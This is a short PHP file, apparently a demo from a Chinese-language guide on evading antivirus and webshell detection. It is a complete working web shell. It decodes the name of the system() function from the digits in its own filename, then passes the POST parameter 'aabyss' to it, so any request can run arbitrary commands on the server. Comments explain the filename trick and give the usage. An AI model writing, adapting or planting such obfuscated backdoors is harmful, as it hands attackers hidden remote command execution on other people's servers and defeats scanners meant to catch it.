<?php
// Demo for Guide 2.2 Custom Function + Filename Obfuscation | 手册 2.2 自定义函数+文件名混淆
// 注意：本文件名 976534.php 是免杀逻辑的一部分，请勿改名！
// substr(__FILE__, -10, 6) 从文件名中提取出 976534
// 用法 Usage: POST aabyss=<command>
function confusion($a){
    $s = ['A','a','b', 'y', 's', 's', 'T', 'e', 'a', 'm'];
    $tmp = "";
    while ($a>10) {
        $tmp .= $s[$a%10];
        $a = $a/10;
    }
    return $tmp.$s[$a];
}

$f = confusion(intval(substr(__FILE__, -10, 6)));   // sysTem（高危函数）
$f($_POST['aabyss']);        // sysTem($_POST['aabyss']);
